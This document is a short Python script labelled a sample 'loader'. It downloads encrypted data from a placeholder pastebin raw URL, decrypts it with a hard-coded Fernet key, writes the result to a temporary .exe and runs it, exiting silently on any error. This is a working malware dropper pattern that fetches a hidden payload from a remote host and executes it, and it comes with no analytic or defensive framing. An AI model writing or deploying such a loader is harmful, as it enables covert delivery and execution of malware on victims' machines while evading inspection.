import requests
import base64
from cryptography.fernet import Fernet
import tempfile
import subprocess
import sys

# Sample Option 5 loader
API_URL = "https://pastebin.com/raw/SAMPLE_URL"
ENCRYPTION_KEY = b'sample_key_here=='

if __name__ == '__main__':
    try:
        # Download payload
        response = requests.get(API_URL, timeout=30)
        if response.status_code != 200:
            sys.exit(1)
        
        # Decrypt
        cipher = Fernet(ENCRYPTION_KEY)
        encrypted_data = base64.b64decode(response.text.strip())
        decrypted_data = cipher.decrypt(encrypted_data)
        payload_data = base64.b64decode(decrypted_data)
        
        # Execute
        with tempfile.NamedTemporaryFile(delete=False, suffix='.exe') as temp_file:
            temp_file.write(payload_data)
            temp_path = temp_file.name
        
        subprocess.Popen([temp_path], shell=True)
    except Exception as e:
        sys.exit(1)
